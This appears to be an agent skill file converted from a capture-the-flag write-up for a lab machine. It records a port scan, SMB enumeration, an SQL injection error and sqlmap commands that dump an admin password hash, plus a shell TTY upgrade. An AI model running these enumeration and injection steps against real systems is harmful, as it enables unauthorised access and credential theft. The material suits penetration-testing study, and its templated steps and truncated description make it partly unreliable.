---
id: challenge-walkthrough-bc6285
name: Walkthrough (62d2d5)
description: 1, port scan and web-content enumerate 21/tcp ftp ftp-anon: Anonymous FTP login allowed 22/tcp ssh 135/tcp msrpc 5985/tcp http 47001/tcp http Firstly, we can check the ftp with anonymous user. Secondly, we have got so many ports for http service, so we guess this machine would have other virtual hosts or sub-domains. From https://admin.megalogistic.com/ There is a login page and we have get some error messages when we test the sql injection. In this place we can found the password would md5 encode. Then we can use hashcat to crack the md5 hash, but sadly we can not crack it. So let's try to ex
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [sqlmap, python, file, hashcat, docker, smbclient]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-60ecc2cb2528
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-60ecc2cb2528.json` (`TECH-48F31701E8633A08`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: ssl-cert: Subject: commonName=admin.megalogistic.com/organizationName=MegaLogistic Ltd/stateOrProvinceName=Some-State/countryName=GR So there would a sub-domain: admin.megalogistic.com

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
smbclient -L {target_ip}

Password for [WORKGROUP\wither]:
session setup failed: NT_STATUS_ACCESS_DENIED

There would need the creds.
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
file docker-toolbox.exe

docker-toolbox.exe: PE32 executable (GUI) Intel 80386, for MS Windows, 8 sections
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: **Warning**: pg_query(): Query failed: ERROR: unterminated quoted string at or near "'admin'');" LINE 1: ...users WHERE username = 'admin' AND password=<REDACTED_SECRET>'admin''); ^ in **/var/www/admin/index.php** on line **10**

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
sqlmap -r sql.request --force-ssl --batch --dbs

sqlmap -r login.request --force-ssl --batch -D public --tables

sqlmap -r login.request --force-ssl --batch -D public -T users --dump

+----------------------------------+----------+
| password                         | username |
+----------------------------------+----------+
| 4a100a85cb5ca3616dcf137918550815 | admin    |
+----------------------------------+----------+
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
python3 -c 'import pty;pty.spawn("bash")'
^Z
stty raw -echo; fg
```

## Placeholders to review

`WORKGROUP`, `NT_STATUS_ACCESS_DENIED`, `PE32`, `GUI`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
